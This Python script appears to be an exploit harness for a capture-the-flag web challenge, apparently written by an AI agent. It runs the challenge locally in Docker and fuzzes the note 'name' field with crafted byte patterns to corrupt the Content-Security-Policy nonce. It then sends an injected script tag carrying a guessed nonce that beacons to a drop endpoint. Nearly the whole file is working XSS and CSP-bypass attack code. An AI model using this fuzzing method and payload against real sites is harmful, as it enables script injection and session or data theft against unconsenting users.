#!/usr/bin/env python3
from __future__ import annotations

import collections
import http.client
import json
import os
import re
import struct
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
CHAL_ROOT = ROOT.parents[2]
BASE = "http://127.0.0.1:28080"
CONTAINER = "xdd-codex08-local"
JSON_OUT = ROOT / "66_short_nonce_header_oracle.json"
TEXT_OUT = ROOT / "66_short_nonce_header_oracle.out"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def req(path_or_url: str, data: bytes | None = None, headers: dict[str, str] | None = None) -> tuple[int, dict, bytes]:
    url = path_or_url if path_or_url.startswith("http") else BASE + path_or_url
    request = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        with OPENER.open(request, timeout=5) as res:
            try:
                body = res.read(400_000)
            except http.client.IncompleteRead as e:
                body = e.partial or b""
            return res.status, dict(res.headers), body
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read(400_000)
    except Exception as e:
        return 0, {"X-Codex-Error": type(e).__name__ + ":" + str(e)}, b""


def start_stack() -> None:
    subprocess.run(["docker", "rm", "-f", CONTAINER], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    env = os.environ.copy()
    env["APP_PORT"] = "28080"
    env["REVIEW_PORT"] = "28081"
    p = subprocess.run(
        ["bash", str(ROOT / "02_build_run_local_stack.sh")],
        cwd=str(CHAL_ROOT),
        env=env,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        timeout=90,
    )
    if p.returncode != 0:
        raise RuntimeError(f"stack start failed\nstdout={p.stdout}\nstderr={p.stderr}")
    for _ in range(50):
        status, _headers, _body = req("/")
        if status == 200:
            return
        time.sleep(0.1)
    raise RuntimeError("local stack did not respond")


def stop_stack() -> None:
    subprocess.run(["docker", "rm", "-f", CONTAINER], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def create_note(name: bytes, memo: bytes = b"", slot: str = "codex66") -> str | None:
    body = b"&".join(
        [
            b"name=" + urllib.parse.quote_from_bytes(name).encode(),
            b"memo=" + urllib.parse.quote_from_bytes(memo).encode(),
            b"slot=" + urllib.parse.quote(slot).encode(),
        ]
    )
    status, headers, body_bytes = req(
        "/draft.php",
        body,
        {"Content-Type": "application/x-www-form-urlencoded"},
    )
    loc = headers.get("Location", "")
    if status != 303 or not re.search(r"id=[a-f0-9]{32}", loc):
        return None
    return loc


def nonce_from_csp(csp: str) -> str | None:
    m = re.search(r"script-src 'nonce-([^']*)'", csp)
    return m.group(1) if m else None


def build_cases() -> list[tuple[str, bytes]]:
    # Patterns are aimed at the browser-valid short nonce result from iteration 50:
    # make the target length 1 and/or inject a known "A"/"COD3XSS" payload.
    patterns = [
        ("qword_len1_then_A", struct.pack("<Q", 1) + b"A\0" + b"B" * 6),
        ("A_then_zeros", b"A" + b"\0" * 15),
        ("marker_then_zeros", b"COD3XSS" + b"\0" * 9),
        ("hex_A32", b"A" * 32),
        ("len1_struct_marker", struct.pack("<Q", 1) + b"COD3XSS\0"),
    ]
    cases: list[tuple[str, bytes]] = []
    for q in range(0, 37):
        for pad in [0, 1, 2, 3, 4, 5, 6, 7, 8, 12, 16, 24, 32]:
            for pname, tail in patterns:
                name = b"'" * q + b"P" * pad + tail
                if len(name) <= 520:
                    cases.append((f"q{q:02d}_p{pad:02d}_{pname}", name))
    return cases


def main() -> int:
    start_stack()
    try:
        cases = build_cases()
        results = []
        for idx, (label, name) in enumerate(cases):
            loc = create_note(name, b"", slot=f"codex66-{idx}")
            if not loc:
                results.append({"label": label, "draft_failed": True, "name_len": len(name)})
                continue
            carry = "<script nonce=\"A\">new Image().src='/drop.php?slot=codex66-hit'</script>"
            status, headers, body = req(loc + "&" + urllib.parse.urlencode({"carry": carry}))
            csp = headers.get("Content-Security-Policy", "")
            nonce = nonce_from_csp(csp)
            normal_nonce = bool(nonce and re.fullmatch(r"[0-9a-f]{32}", nonce))
            interesting = (
                status != 200
                or not normal_nonce
                or "COD3XSS" in csp
                or "nonce-A'" in csp
                or "nonce-1'" in csp
                or (nonce is not None and len(nonce) != 32)
            )
            results.append(
                {
                    "label": label,
                    "status": status,
                    "name_len": len(name),
                    "body_len": len(body),
                    "csp": csp,
                    "nonce": nonce,
                    "normal_nonce": normal_nonce,
                    "interesting": interesting,
                    "error": headers.get("X-Codex-Error"),
                }
            )
    finally:
        stop_stack()

    status_counts = collections.Counter(str(r.get("status")) for r in results)
    interesting = [r for r in results if r.get("interesting")]
    summary = {
        "base": BASE,
        "case_count": len(results),
        "status_counts": dict(status_counts),
        "interesting_count": len(interesting),
        "interesting": interesting[:200],
        "results": results,
    }
    JSON_OUT.write_text(json.dumps(summary, indent=2, sort_keys=True))
    lines = [
        "# short nonce header oracle",
        f"case_count={len(results)} status_counts={dict(status_counts)} interesting_count={len(interesting)}",
    ]
    for r in interesting[:60]:
        lines.append(
            f"{r['label']}: status={r.get('status')} name_len={r.get('name_len')} "
            f"nonce={r.get('nonce')!r} normal={r.get('normal_nonce')} err={r.get('error')}"
        )
    TEXT_OUT.write_text("\n".join(lines) + "\n")
    print(TEXT_OUT.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
